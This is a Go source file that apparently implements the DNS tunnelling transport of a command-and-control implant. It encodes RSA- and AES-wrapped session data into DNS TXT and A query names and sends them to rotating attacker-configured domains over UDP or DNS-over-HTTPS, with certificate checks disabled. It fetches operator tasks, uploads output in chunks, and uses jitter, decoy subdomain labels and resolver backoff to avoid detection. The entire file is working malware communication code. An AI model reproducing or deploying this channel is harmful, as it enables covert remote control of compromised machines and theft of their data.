package main

import (
	"bytes"
	"crypto/tls"
	"encoding/binary"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"net/http"
	"strings"
	"time"
)

const (
	dnsMaxDomains       = 16
	dnsDefaultPacketLen = 1024
	dnsMaxPacketLen     = 64000
	dnsUDPQueryBufSize  = 4096
	dnsDoHQueryBufSize  = 512
	dnsDefaultLabelLen  = 48
	dnsMaxSafeFrame     = 60
	dnsMetaSize         = 8
	dnsHeaderSize       = dnsMetaSize + 8
	dnsMaxUploadSize    = 4 << 20
	dnsSignalBits       = 0x1
)

var dnsSleep = time.Sleep

type dnsConnector struct {
	baseConnector
	domains             []string
	currentDomainIndex  uint32
	pendingDomainSwitch bool
	pendingDomainIndex  uint32
	rotationMode        uint32
	resolvers           []string
	dohResolvers        []dohResolverInfo
	currentResolver     uint32
	resolverFailCount   []uint32
	resolverDisabled    []uint32
	currentDohResolver  uint32
	dohFailCount        []uint32
	dohDisabled         []uint32
	dnsMode             uint32
	packetSize          uint32
	labelSize           uint32
	qtype               string
	userAgent           string
	sid                 string
	seq                 uint32
	idx                 uint32
	hiSent              bool
	hiOffset            uint32
	hiRetries           uint32
	hiBeat              []byte
	plainBeat           []byte
	recv                []byte
	downBuf             []byte
	downTotal           uint32
	downFilled          uint32
	downAckOffset       uint32
	downTaskNonce       uint32
	confirmedOffsets    []uint32
	lastAckNextExpected uint32
	uploadNeedsReset    bool
	hasPendingTasks     bool
	forcePoll           bool
	nextForcePollMs     uint32
	lastExchangeHadData bool
	lastQueryOk         bool
	consecutiveFailures uint32
	lastUpTotal         uint32
	lastDownTotal       uint32
	pendingUpload       []byte
	uploadBackoffMs     uint32
	nextUploadAttemptMs uint32
	burstEnabled        uint32
	burstSleep          uint32
	burstJitter         uint32
	sleepDelaySeconds   uint32
	rsaPublicN          string
	rsaPublicE          string
	queryOverride       func(qname string, qtype string) ([]byte, bool)
}

type dohResolverInfo struct {
	Host string
	Path string
	Port uint16
}

func newDNSConnector() *dnsConnector {
	return &dnsConnector{}
}

func (c *dnsConnector) SetProfile(cfg *agentConfig, beat []byte) error {
	c.resolvers = parseResolverList(cfg.DNS.Resolvers)
	c.dohResolvers = parseDohResolverList(cfg.DNS.DohResolvers)
	c.resolverFailCount = make([]uint32, len(c.resolvers))
	c.resolverDisabled = make([]uint32, len(c.resolvers))
	c.dohFailCount = make([]uint32, len(c.dohResolvers))
	c.dohDisabled = make([]uint32, len(c.dohResolvers))
	c.dnsMode = cfg.DNS.DNSMode
	c.burstEnabled = cfg.DNS.BurstEnabled
	c.burstSleep = cfg.DNS.BurstSleep
	c.burstJitter = cfg.DNS.BurstJitter
	c.sleepDelaySeconds = cfg.SleepDelay
	c.rotationMode = cfg.DNS.RotationMode
	if !validRotationMode(c.rotationMode) {
		c.rotationMode = rotationRoundRobin
	}
	c.packetSize = cfg.DNS.PacketSize
	if c.packetSize == 0 {
		c.packetSize = dnsDefaultPacketLen
	}
	if c.packetSize > dnsMaxPacketLen {
		c.packetSize = dnsMaxPacketLen
	}
	c.labelSize = cfg.DNS.LabelSize
	if c.labelSize == 0 || c.labelSize > dnsMaxLabelSize {
		c.labelSize = dnsDefaultLabelLen
	}
	c.qtype = "TXT"
	c.userAgent = cfg.DNS.UserAgent
	c.rsaPublicN = cfg.DNS.RSAPublicN
	c.rsaPublicE = cfg.DNS.RSAPublicE
	c.domains = c.domains[:0]
	for _, domain := range cfg.DNS.Domains {
		clean := cleanFirstDNSName(domain)
		if clean != "" && len(c.domains) < dnsMaxDomains {
			c.domains = append(c.domains, clean)
		}
	}
	if len(beat) >= 8 {
		c.sid = fmt.Sprintf("%08x", binary.BigEndian.Uint32(beat[4:8]))
	}
	if len(beat) < 8 {
		return fmt.Errorf("invalid dns beat")
	}
	if c.rsaPublicN == "" || c.rsaPublicE == "" || len(beat) <= 64 {
		return fmt.Errorf("invalid dns session profile")
	}
	sessionKey := beat[48:64]
	c.plainBeat = append([]byte(nil), beat...)
	hiBeat, err := buildSessionEnvelope(beat, sessionKey, c.rsaPublicN, c.rsaPublicE)
	if err != nil {
		return err
	}
	c.hiBeat = hiBeat
	c.hiRetries = 3
	return nil
}

func (c *dnsConnector) Exchange(plain []byte, sessionKey []byte) {
	c.recv = nil
	c.lastExchangeHadData = len(plain) > 0
	c.updateForcePollTimer()
	appliedPendingSwitch := false
	if len(c.pendingUpload) != 0 {
		now := dnsNowMs()
		if now >= c.nextUploadAttemptMs {
			c.sendData(c.pendingUpload, sessionKey)
			if c.lastQueryOk {
				c.pendingUpload = nil
				c.uploadBackoffMs = 0
				c.nextUploadAttemptMs = 0
				if c.pendingDomainSwitch {
					c.applyPendingDomainSwitch()
					appliedPendingSwitch = true
				}
			} else {
				base := c.uploadBackoffMs
				if base == 0 {
					base = 500
				}
				next := base * 2
				if next > 30000 {
					next = 30000
				}
				c.uploadBackoffMs = next
				tick := dnsNowMs()
				c.nextUploadAttemptMs = tick + c.uploadBackoffMs + (tick & 0x3ff)
			}
		} else {
			c.sendData(nil, sessionKey)
		}
	} else if len(plain) > 0 {
		encrypted, err := c.buildUploadSessionData(plain, sessionKey)
		if err == nil && len(encrypted) != 0 {
			c.sendData(encrypted, sessionKey)
			if !c.lastQueryOk {
				c.pendingUpload = append(c.pendingUpload[:0], encrypted...)
				c.uploadBackoffMs = 500
				tick := dnsNowMs()
				c.nextUploadAttemptMs = tick + c.uploadBackoffMs + (tick & 0x3ff)
			}
		}
		if c.lastQueryOk && c.pendingDomainSwitch {
			c.applyPendingDomainSwitch()
			appliedPendingSwitch = true
		}
	} else {
		c.sendData(nil, sessionKey)
		if c.lastQueryOk && c.pendingDomainSwitch {
			c.applyPendingDomainSwitch()
			appliedPendingSwitch = true
		}
	}
	if len(c.recv) > 0 && !looksLikeTaskBuffer(c.recv) {
		if plainResponse, err := aesCBCDecrypt(c.recv, sessionKey); err == nil {
			c.recv = plainResponse
		}
	}
	if !appliedPendingSwitch {
		c.applyDomainRotation()
	}
}

func (c *dnsConnector) UpdateSessionKey(sessionKey []byte) {
	if len(sessionKey) != 16 || len(c.plainBeat) < 64 {
		return
	}
	copy(c.plainBeat[48:64], sessionKey)
	hiBeat, err := buildSessionEnvelope(c.plainBeat, sessionKey, c.rsaPublicN, c.rsaPublicE)
	if err == nil {
		c.hiBeat = hiBeat
		c.hiOffset = 0
		c.hiSent = false
		c.hiRetries = 3
	}
}

func (c *dnsConnector) RecvData() []byte { return c.recv }
func (c *dnsConnector) RecvClear()       { c.recv = nil }
func (c *dnsConnector) Close() error {
	c.recv = nil
	c.hiBeat = nil
	c.plainBeat = nil
	c.pendingUpload = nil
	c.uploadBackoffMs = 0
	c.nextUploadAttemptMs = 0
	c.resetDownload()
	c.resetUploadState()
	return nil
}

func (c *dnsConnector) HasPendingOutput() bool {
	return len(c.pendingUpload) != 0
}

func (c *dnsConnector) isBusy() bool {
	return len(c.downBuf) != 0 || c.hasPendingTasks || len(c.pendingUpload) != 0
}

func (c *dnsConnector) updateForcePollTimer() {
	now := dnsNowMs()
	if c.nextForcePollMs == 0 {
		c.nextForcePollMs = now + 1500 + (now & 0x3ff)
	}
	idle := !c.lastExchangeHadData && !c.isBusy()
	if !idle || now < c.nextForcePollMs {
		return
	}
	baseSleep := c.sleepDelaySeconds
	interval := baseSleep * 3000
	if interval < 6000 {
		interval = 6000
	}
	if interval > 60000 {
		interval = 60000
	}
	interval += now & 0x3ff
	c.nextForcePollMs = now + interval
	if !c.forcePoll {
		c.forcePoll = true
	}
}

func dnsBuildAckData(ackOffset uint32, nonce uint32, taskNonce uint32) []byte {
	out := make([]byte, 12)
	binary.BigEndian.PutUint32(out[0:4], ackOffset)
	binary.BigEndian.PutUint32(out[4:8], nonce)
	binary.BigEndian.PutUint32(out[8:12], taskNonce)
	return out
}

func dnsParsePutAckResponse(response []byte) (nextExpected uint32, complete bool, needsReset bool, ok bool) {
	if len(response) < 4 {
		return 0, false, false, false
	}
	flags := response[0]
	nextExpected = uint32(response[1])<<16 | uint32(response[2])<<8 | uint32(response[3])
	complete = flags&0x01 != 0
	needsReset = flags&0x02 != 0
	return nextExpected, complete, needsReset, true
}

func dnsBuildWireSeq(logicalSeq uint32, signalBits uint32) uint32 {
	seqCounter := logicalSeq & 0x0fff
	sig := signalBits & 0x0f
	return (sig << 12) | seqCounter
}

func (c *dnsConnector) resetDownload() {
	c.downBuf = nil
	c.downTotal = 0
	c.downFilled = 0
	c.downAckOffset = 0
	c.downTaskNonce = 0
	c.hasPendingTasks = false
}

func (c *dnsConnector) resetUploadState() {
	c.confirmedOffsets = nil
	c.lastAckNextExpected = 0
	c.uploadNeedsReset = false
}

func (c *dnsConnector) isOffsetConfirmed(offset uint32) bool {
	for _, confirmed := range c.confirmedOffsets {
		if confirmed == offset {
			return true
		}
	}
	return false
}

func (c *dnsConnector) markOffsetConfirmed(offset uint32) {
	if len(c.confirmedOffsets) >= 256 || c.isOffsetConfirmed(offset) {
		return
	}
	c.confirmedOffsets = append(c.confirmedOffsets, offset)
}

func (c *dnsConnector) finalizeDownload() {
	if len(c.downBuf) == 0 || c.downTotal == 0 {
		return
	}
	finalBuf := c.downBuf
	finalSize := c.downTotal
	if unframed, ok := dnsUnframe(c.downBuf, 4<<20); ok {
		finalBuf = unframed
		finalSize = uint32(len(unframed))
	}
	c.recv = append([]byte(nil), finalBuf[:finalSize]...)
	c.lastDownTotal = finalSize
	c.downAckOffset = c.downTotal
	c.downBuf = nil
	c.downTotal = 0
	c.downFilled = 0
	c.hasPendingTasks = false
}

func (c *dnsConnector) processDownloadChunk(binBuf []byte, reqOffset uint32) bool {
	const headerSize = 8
	if len(binBuf) <= headerSize {
		c.recv = append([]byte(nil), binBuf...)
		return true
	}
	total := binary.BigEndian.Uint32(binBuf[0:4])
	offset := binary.BigEndian.Uint32(binBuf[4:8])
	chunk := binBuf[headerSize:]
	if total > 4<<20 || total == 0 || offset >= total {
		c.resetDownload()
		return false
	}
	chunkTaskNonce := uint32(0)
	if offset == 0 && len(chunk) >= 9 {
		chunkTaskNonce = binary.LittleEndian.Uint32(chunk[1:5])
	}
	isNewTask := false
	isValidContinuation := false
	switch {
	case len(c.downBuf) == 0 || c.downTotal == 0:
		isNewTask = true
	case c.downTotal != total:
		isNewTask = true
	case offset == 0 && chunkTaskNonce != 0:
		if chunkTaskNonce != c.downTaskNonce {
			isNewTask = true
		} else if c.downFilled > 0 && c.downAckOffset > 0 {
			return true
		}
	default:
		isValidContinuation = true
	}
	if isValidContinuation && offset != reqOffset {
		if offset == 0 && len(chunk) >= 9 {
			newNonce := binary.LittleEndian.Uint32(chunk[1:5])
			if newNonce != 0 && newNonce != c.downTaskNonce {
				c.resetDownload()
				isNewTask = true
				chunkTaskNonce = newNonce
			} else {
				return false
			}
		} else if offset < reqOffset {
			return true
		} else {
			return false
		}
	}
	if isNewTask {
		c.downBuf = make([]byte, total)
		c.downTotal = total
		c.downFilled = 0
		c.downAckOffset = 0
		if offset == 0 && chunkTaskNonce != 0 {
			c.downTaskNonce = chunkTaskNonce
		}
		if offset != 0 {
			return false
		}
	}
	end := offset + uint32(len(chunk))
	if end > total {
		end = total
	}
	n := end - offset
	copy(c.downBuf[offset:end], chunk[:n])
	if offset+n > c.downFilled {
		c.downFilled = offset + n
	}
	c.downAckOffset = c.downFilled
	if c.downFilled >= c.downTotal {
		c.finalizeDownload()
	}
	return true
}

func (c *dnsConnector) burstSleepMillis() uint32 {
	if c.burstEnabled == 0 {
		return 0
	}
	base := c.burstSleep
	if base == 0 {
		base = 50
	}
	jitterPct := c.burstJitter
	if jitterPct > 0 && jitterPct <= 90 {
		jitterRange := (base * jitterPct) / 100
		jitterDelta := rand.Uint32() % (jitterRange + 1)
		base = base - (jitterRange / 2) + jitterDelta
		if base < 10 {
			base = 10
		}
	}
	return base
}

func (c *dnsConnector) Sleep(workingSleep uint32, sleepDelay uint32, jitter uint32, hasOutput bool) {
	c.sleepDelaySeconds = sleepDelay
	busy := c.isBusy() || c.uploadNeedsReset
	burst := busy || c.lastUpTotal >= 1024 || c.lastDownTotal >= 1024 || hasOutput
	if burst && c.burstEnabled != 0 {
		time.Sleep(time.Duration(c.burstSleepMillis()) * time.Millisecond)
		c.resetTrafficTotals()
		return
	}
	waitMask(workingSleep, sleepDelay, jitter)
	if burst {
		c.resetTrafficTotals()
	}
}

func (c *dnsConnector) resetTrafficTotals() {
	c.lastUpTotal = 0
	c.lastDownTotal = 0
}

func (c *dnsConnector) uploadPacingMillis() uint32 {
	if sleepMs := c.burstSleepMillis(); sleepMs > 0 {
		return sleepMs
	}
	if c.sleepDelaySeconds > 0 {
		return c.sleepDelaySeconds * 1000
	}
	return 0
}

func (c *dnsConnector) buildUploadSessionData(plain []byte, sessionKey []byte) ([]byte, error) {
	payload := plain
	flags := byte(0)
	if len(payload) > 512 {
		if compressed, ok := dnsCompress(payload); ok {
			payload = compressed
			flags = 1
		}
	}
	session := make([]byte, 5+len(payload))
	session[0] = flags
	binary.LittleEndian.PutUint32(session[1:5], uint32(len(plain)))
	copy(session[5:], payload)
	return aesCBCEncrypt(session, sessionKey)
}

func looksLikeTaskBuffer(data []byte) bool {
	if len(data) < 4 {
		return false
	}
	size := binary.LittleEndian.Uint32(data[:4])
	return size <= uint32(len(data)-4) && size+4 == uint32(len(data))
}

func (c *dnsConnector) sendData(data []byte, sessionKey []byte) {
	pkt := c.packetSize
	if pkt == 0 {
		pkt = dnsDefaultPacketLen
	}
	if pkt > dnsMaxPacketLen {
		pkt = dnsMaxPacketLen
	}
	if !c.hiSent && len(c.hiBeat) > 0 {
		if !c.sendHiBeat(pkt) {
			return
		}
	}
	if len(data) > 0 {
		c.sendUpload(data, sessionKey, pkt)
		return
	}
	if !c.forcePoll && len(c.downBuf) == 0 && (!c.hasPendingTasks || c.consecutiveFailures > 0) {
		c.sendHeartbeat(sessionKey)
		if !c.hasPendingTasks {
			return
		}
	}
	if c.forcePoll {
		c.forcePoll = false
	}
	c.requestDownload(sessionKey)
}

func (c *dnsConnector) sendHiBeat(pkt uint32) bool {
	maxChunk := pkt
	if maxChunk > dnsMaxSafeFrame {
		maxChunk = dnsMaxSafeFrame
	}
	if maxChunk <= 8 {
		maxChunk = dnsMaxSafeFrame
	}
	maxChunk -= 8
	for c.hiOffset < uint32(len(c.hiBeat)) {
		chunk := uint32(len(c.hiBeat)) - c.hiOffset
		if chunk > maxChunk {
			chunk = maxChunk
		}
		frame := make([]byte, 8+chunk)
		binary.BigEndian.PutUint32(frame[0:4], uint32(len(c.hiBeat)))
		binary.BigEndian.PutUint32(frame[4:8], c.hiOffset)
		copy(frame[8:], c.hiBeat[c.hiOffset:c.hiOffset+chunk])
		label, err := dnsBuildDataLabels(frame, int(c.labelSize))
		if err != nil {
			return false
		}
		wireSeq := dnsBuildWireSeq(c.seq+1, dnsSignalBits)
		c.seq++
		qname := dnsBuildQName(c.sid, "www", wireSeq, c.idx, label, c.currentDomain())
		if _, ok := c.queryWithRotation(qname, c.qtype); !ok {
			c.lastQueryOk = false
			if c.hiRetries > 0 {
				c.hiRetries--
			}
			return false
		}
		c.lastQueryOk = true
		c.hiOffset += chunk
	}
	c.hiSent = true
	c.hiOffset = 0
	c.consecutiveFailures = 0
	return true
}

func (c *dnsConnector) sendUpload(data []byte, sessionKey []byte, pkt uint32) {
	total := uint32(len(data))
	if total > dnsMaxUploadSize {
		total = dnsMaxUploadSize
	}
	maxChunk := pkt
	if maxChunk <= dnsHeaderSize {
		maxChunk = dnsHeaderSize + 1
	}
	maxChunk -= dnsHeaderSize
	if maxChunk+dnsHeaderSize > dnsMaxSafeFrame {
		maxChunk = dnsMaxSafeFrame - dnsHeaderSize
	}
	c.resetUploadState()
	seqForSend := c.seq + 1
	c.seq = seqForSend
	offset := uint32(0)
	uploadComplete := false
	retries := 5
	for !uploadComplete && retries > 0 {
		sendOffset := offset
		for sendOffset < total && c.isOffsetConfirmed(sendOffset) {
			sendOffset += maxChunk
		}
		if sendOffset >= total {
			uploadComplete = true
			break
		}
		chunk := total - sendOffset
		if chunk > maxChunk {
			chunk = maxChunk
		}
		frame := make([]byte, dnsHeaderSize+chunk)
		frame[0] = 1
		if c.downAckOffset > 0 {
			frame[1] |= 0x01
			binary.LittleEndian.PutUint32(frame[4:8], c.downAckOffset)
		}
		binary.BigEndian.PutUint32(frame[dnsMetaSize:dnsMetaSize+4], total)
		binary.BigEndian.PutUint32(frame[dnsMetaSize+4:dnsMetaSize+8], sendOffset)
		copy(frame[dnsHeaderSize:], data[sendOffset:sendOffset+chunk])
		encrypted, err := aesCBCEncrypt(frame, sessionKey)
		if err != nil {
			return
		}
		label, err := dnsBuildDataLabels(encrypted, int(c.labelSize))
		if err != nil {
			return
		}
		qname := dnsBuildQName(c.sid, "cdn", dnsBuildWireSeq(seqForSend, dnsSignalBits), c.idx, label, c.currentDomain())
		var response []byte
		var ok bool
		for retry := 0; retry < 3 && !ok; retry++ {
			if retry > 0 {
				dnsSleep(time.Duration(100+(dnsNowMs()%50)) * time.Millisecond)
			}
			response, ok = c.queryWithRotation(qname, c.qtype)
		}
		if !ok {
			c.lastQueryOk = false
			retries--
			continue
		}
		nextExpected, complete, needsReset, parsed := dnsParsePutAckResponse(response)
		if parsed {
			if needsReset {
				c.resetUploadState()
				offset = 0
				retries--
				continue
			}
			if complete {
				uploadComplete = true
				break
			}
			c.markOffsetConfirmed(sendOffset)
			c.lastAckNextExpected = nextExpected
			if nextExpected < sendOffset && !c.isOffsetConfirmed(nextExpected) {
				offset = nextExpected
			} else {
				offset = sendOffset + chunk
			}
		} else {
			c.markOffsetConfirmed(sendOffset)
			offset = sendOffset + chunk
		}
		if sleepMs := c.uploadPacingMillis(); sleepMs > 0 {
			dnsSleep(time.Duration(sleepMs) * time.Millisecond)
		}
	}
	if uploadComplete || offset >= total {
		c.lastUpTotal = total
		c.lastQueryOk = true
		c.consecutiveFailures = 0
	} else {
		c.lastQueryOk = false
		c.consecutiveFailures++
		if c.consecutiveFailures >= 5 {
			c.hasPendingTasks = false
		}
	}
	if c.downAckOffset > 0 {
		c.sendAck(sessionKey)
	}
}

func (c *dnsConnector) applyDomainRotation() {
	if len(c.domains) <= 1 {
		return
	}
	switch c.rotationMode {
	case rotationFallback:
		if !c.lastQueryOk {
			c.rotateDomain()
		}
	case rotationRandom:
		c.currentDomainIndex = rand.Uint32() % uint32(len(c.domains))
	default:
		c.rotateDomain()
	}
}

func (c *dnsConnector) rotateDomain() {
	if len(c.domains) == 0 {
		c.currentDomainIndex = 0
		return
	}
	c.currentDomainIndex = (c.currentDomainIndex + 1) % uint32(len(c.domains))
}

func (c *dnsConnector) applyPendingDomainSwitch() {
	if !c.pendingDomainSwitch {
		return
	}
	if len(c.domains) > 0 && c.pendingDomainIndex < uint32(len(c.domains)) {
		c.currentDomainIndex = c.pendingDomainIndex
	}
	c.rotationMode = rotationFallback
	c.pendingDomainSwitch = false
	c.pendingDomainIndex = 0
}

func (c *dnsConnector) sendHeartbeat(sessionKey []byte) {
	nonce := dnsNowMs() ^ (c.seq * 7919)
	encrypted, err := aesCBCEncrypt(dnsBuildAckData(c.downAckOffset, nonce, c.downTaskNonce), sessionKey)
	if err != nil {
		return
	}
	qname := dnsBuildQName(c.sid, "hb", dnsBuildWireSeq(c.seq+1, dnsSignalBits), c.idx, dnsBase32Encode(encrypted), c.currentDomain())
	response, ok := c.queryWithRotation(qname, "A")
	if ok && len(response) >= 4 {
		c.lastQueryOk = true
		c.consecutiveFailures = 0
		flags := response[0]
		if flags&0x02 != 0 {
			c.uploadNeedsReset = true
			c.resetUploadState()
		}
		if flags&0x01 == 0 {
			c.seq++
			c.downAckOffset = 0
			c.hasPendingTasks = false
			return
		}
		c.hasPendingTasks = true
		c.seq++
		return
	}
	c.lastQueryOk = false
	c.consecutiveFailures++
	if c.consecutiveFailures >= 5 {
		c.hasPendingTasks = false
		c.downAckOffset = 0
	}
}

func (c *dnsConnector) sendAck(sessionKey []byte) {
	nonce := dnsNowMs() ^ (c.seq * 7919) ^ 0xACEACE
	encrypted, err := aesCBCEncrypt(dnsBuildAckData(c.downAckOffset, nonce, c.downTaskNonce), sessionKey)
	if err != nil {
		return
	}
	c.seq++
	qname := dnsBuildQName(c.sid, "hb", c.seq, c.idx, dnsBase32Encode(encrypted), c.currentDomain())
	_, _ = c.queryWithRotation(qname, "A")
}

func (c *dnsConnector) requestDownload(sessionKey []byte) {
	reqOffset := c.downFilled
	nonce := dnsNowMs() ^ (c.seq << 16) ^ (reqOffset * 31337)
	reqData := make([]byte, 8)
	binary.BigEndian.PutUint32(reqData[0:4], reqOffset)
	binary.BigEndian.PutUint32(reqData[4:8], nonce)
	encrypted, err := aesCBCEncrypt(reqData, sessionKey)
	if err != nil {
		return
	}
	c.seq++
	qname := dnsBuildQName(c.sid, "api", dnsBuildWireSeq(c.seq, dnsSignalBits), c.idx, dnsBase32Encode(encrypted), c.currentDomain())
	response, ok := c.queryWithRotation(qname, c.qtype)
	if !ok || len(response) == 0 {
		c.lastQueryOk = false
		c.consecutiveFailures++
		if c.consecutiveFailures >= 5 {
			c.hasPendingTasks = false
			c.downAckOffset = 0
		}
		return
	}
	c.lastQueryOk = true
	c.consecutiveFailures = 0
	if (len(response) == 2 && response[0] == 'O' && response[1] == 'K') || len(response) <= 4 {
		c.hasPendingTasks = false
		return
	}
	bin := dnsBase64Decode(string(response))
	if len(bin) == 0 {
		c.resetDownload()
		return
	}
	plain, err := aesCBCDecrypt(bin, sessionKey)
	if err != nil {
		c.resetDownload()
		return
	}
	if len(plain) > 1024 {
		c.resetDownload()
		return
	}
	_ = c.processDownloadChunk(plain, reqOffset)
}

func (c *dnsConnector) currentDomain() string {
	if len(c.domains) == 0 {
		return ""
	}
	return c.domains[c.currentDomainIndex%uint32(len(c.domains))]
}

func (c *dnsConnector) querySingle(qname string, resolver string, qtype string) ([]byte, bool) {
	return c.querySingleAddress(qname, net.JoinHostPort(resolver, "53"), qtype)
}

func (c *dnsConnector) querySingleAddress(qname string, address string, qtype string) ([]byte, bool) {
	query, err := dnsBuildWireQuery(qname, qtype, uint16(time.Now().UnixNano()))
	if err != nil {
		return nil, false
	}
	if len(query) > dnsUDPQueryBufSize {
		return nil, false
	}
	conn, err := net.DialTimeout("udp", address, 3*time.Second)
	if err != nil {
		return nil, false
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
	if _, err = conn.Write(query); err != nil {
		return nil, false
	}
	resp := make([]byte, 4096)
	n, err := conn.Read(resp)
	if err != nil || n <= 12 {
		return nil, false
	}
	return dnsParseWireResponse(resp[:n], qtype)
}

func (c *dnsConnector) queryDoH(qname string, resolver dohResolverInfo, qtype string) ([]byte, bool) {
	query, err := dnsBuildWireQuery(qname, qtype, uint16(time.Now().UnixNano()))
	if err != nil {
		return nil, false
	}
	if len(query) > dnsDoHQueryBufSize {
		return nil, false
	}
	url := fmt.Sprintf("https://%s%s", resolver.Host, resolver.Path)
	if resolver.Port != 443 {
		url = fmt.Sprintf("https://%s:%d%s", resolver.Host, resolver.Port, resolver.Path)
	}
	req, err := http.NewRequest(http.MethodPost, url, bytes.NewReader(query))
	if err != nil {
		return nil, false
	}
	req.Header.Set("Content-Type", "application/dns-message")
	req.Header.Set("Accept", "application/dns-message")
	req.Header.Set("User-Agent", c.userAgent)
	client := &http.Client{
		Timeout: 10 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, false
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, false
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 4096))
	if err != nil || len(body) <= 12 {
		return nil, false
	}
	return dnsParseWireResponse(body, qtype)
}

func (c *dnsConnector) queryUDPWithRotation(qname string, qtype string) ([]byte, bool) {
	if len(c.resolvers) == 0 {
		return nil, false
	}
	for i := range c.resolvers {
		idx := (int(c.currentResolver) + i) % len(c.resolvers)
		now := dnsNowMs()
		if idx < len(c.resolverDisabled) && c.resolverDisabled[idx] != 0 && now < c.resolverDisabled[idx] {
			continue
		}
		if out, ok := c.querySingle(qname, c.resolvers[idx], qtype); ok {
			c.currentResolver = uint32(idx)
			c.resolverFailCount[idx] = 0
			c.resolverDisabled[idx] = 0
			return out, true
		}
		c.markResolverFailure(idx, false)
	}
	return nil, false
}

func (c *dnsConnector) queryDoHWithRotation(qname string, qtype string) ([]byte, bool) {
	if len(c.dohResolvers) == 0 {
		return nil, false
	}
	for i := range c.dohResolvers {
		idx := (int(c.currentDohResolver) + i) % len(c.dohResolvers)
		now := dnsNowMs()
		if idx < len(c.dohDisabled) && c.dohDisabled[idx] != 0 && now < c.dohDisabled[idx] {
			continue
		}
		if out, ok := c.queryDoH(qname, c.dohResolvers[idx], qtype); ok {
			c.currentDohResolver = uint32(idx)
			c.dohFailCount[idx] = 0
			c.dohDisabled[idx] = 0
			return out, true
		}
		c.markResolverFailure(idx, true)
	}
	return nil, false
}

func (c *dnsConnector) queryWithRotation(qname string, qtype string) ([]byte, bool) {
	if c.queryOverride != nil {
		return c.queryOverride(qname, qtype)
	}
	switch c.dnsMode {
	case 0:
		return c.queryUDPWithRotation(qname, qtype)
	case 1:
		return c.queryDoHWithRotation(qname, qtype)
	case 2:
		if out, ok := c.queryUDPWithRotation(qname, qtype); ok {
			return out, true
		}
		return c.queryDoHWithRotation(qname, qtype)
	case 3:
		if out, ok := c.queryDoHWithRotation(qname, qtype); ok {
			return out, true
		}
		return c.queryUDPWithRotation(qname, qtype)
	default:
		return c.queryUDPWithRotation(qname, qtype)
	}
}

func (c *dnsConnector) markResolverFailure(idx int, doh bool) {
	const maxFailCount = 2
	var failCounts []uint32
	var disabled []uint32
	if doh {
		failCounts = c.dohFailCount
		disabled = c.dohDisabled
	} else {
		failCounts = c.resolverFailCount
		disabled = c.resolverDisabled
	}
	if idx < 0 || idx >= len(failCounts) || idx >= len(disabled) {
		return
	}
	failCounts[idx]++
	if failCounts[idx] < maxFailCount {
		return
	}
	backoff := c.resolverFailureBackoffMs()
	current := dnsNowMs()
	jitter := current & 0x0fff
	disabled[idx] = current + backoff + jitter
	failCounts[idx] = 0
}

func (c *dnsConnector) resolverFailureBackoffMs() uint32 {
	if c.sleepDelaySeconds == 0 {
		return 30000
	}
	backoff := c.sleepDelaySeconds * 2000
	if backoff < 5000 {
		return 5000
	}
	if backoff > 30000 {
		return 30000
	}
	return backoff
}

func dnsNowMs() uint32 {
	return uint32(time.Now().UnixMilli())
}

func (c *dnsConnector) HostsList(out *wirePacker) bool {
	if len(c.domains) == 0 {
		packHostMessage(out, true, "No authoritative domains configured\n")
		return true
	}
	var b strings.Builder
	b.WriteString("Rotation mode: ")
	b.WriteString(rotationModeName(c.rotationMode))
	b.WriteByte('\n')
	for i, domain := range c.domains {
		active := ""
		if uint32(i) == c.currentDomainIndex {
			active = " (active)"
		}
		fmt.Fprintf(&b, "  [%d] %s%s\n", i+1, domain, active)
	}
	packHostMessage(out, true, b.String())
	return true
}

func (c *dnsConnector) HostAdd(index uint32, host string, port uint16, out *wirePacker) bool {
	clean := cleanFirstDNSName(host)
	if clean == "" {
		packHostMessage(out, false, "Invalid domain\n")
		return true
	}
	if len(c.domains) >= dnsMaxDomains {
		packHostMessage(out, false, "Maximum number of domains reached\n")
		return true
	}
	if index == 0xffffffff {
		index = uint32(len(c.domains))
	}
	if index > uint32(len(c.domains)) {
		packHostMessage(out, false, "Index out of range\n")
		return true
	}
	c.domains = append(c.domains, "")
	copy(c.domains[index+1:], c.domains[index:])
	c.domains[index] = clean
	if len(c.domains) > 1 && index <= c.currentDomainIndex {
		c.currentDomainIndex++
	}
	if c.pendingDomainSwitch && index <= c.pendingDomainIndex {
		c.pendingDomainIndex++
	}
	packHostMessage(out, true, fmt.Sprintf("Domain added: %s\n", clean))
	return true
}

func (c *dnsConnector) HostRemove(index uint32, out *wirePacker) bool {
	if index >= uint32(len(c.domains)) {
		packHostMessage(out, false, "Index out of range\n")
		return true
	}
	if len(c.domains) <= 1 {
		packHostMessage(out, false, "Cannot remove the last domain\n")
		return true
	}
	removed := c.domains[index]
	oldIndex := c.currentDomainIndex
	c.domains = append(c.domains[:index], c.domains[index+1:]...)
	switch {
	case index < oldIndex:
		c.currentDomainIndex = oldIndex - 1
	case index == oldIndex:
		c.currentDomainIndex = 0
	default:
		c.currentDomainIndex = oldIndex
	}
	if c.currentDomainIndex >= uint32(len(c.domains)) {
		c.currentDomainIndex = 0
	}
	if c.pendingDomainSwitch {
		switch {
		case index < c.pendingDomainIndex:
			c.pendingDomainIndex--
		case index == c.pendingDomainIndex:
			c.pendingDomainSwitch = false
			c.pendingDomainIndex = 0
		}
		if c.pendingDomainIndex >= uint32(len(c.domains)) {
			c.pendingDomainIndex = 0
		}
	}
	packHostMessage(out, true, fmt.Sprintf("Domain removed: %s\n", removed))
	return true
}

func (c *dnsConnector) HostSetMode(mode uint32, out *wirePacker) bool {
	if !validRotationMode(mode) {
		packHostMessage(out, false, "Mode must be 1 (round_robin), 2 (fallback) or 3 (random)\n")
		return true
	}
	c.rotationMode = mode
	c.pendingDomainSwitch = false
	packHostMessage(out, true, fmt.Sprintf("Domain rotation mode set to %s\n", rotationModeName(mode)))
	return true
}

func (c *dnsConnector) HostSwitch(index uint32, out *wirePacker) bool {
	if index >= uint32(len(c.domains)) {
		packHostMessage(out, false, "Index out of range\n")
		return true
	}
	c.pendingDomainSwitch = true
	c.pendingDomainIndex = index
	packHostMessage(out, true, fmt.Sprintf("Switch to domain %d (%s) scheduled after current exchange; mode will be set to fallback\n", index+1, c.domains[index]))
	return true
}

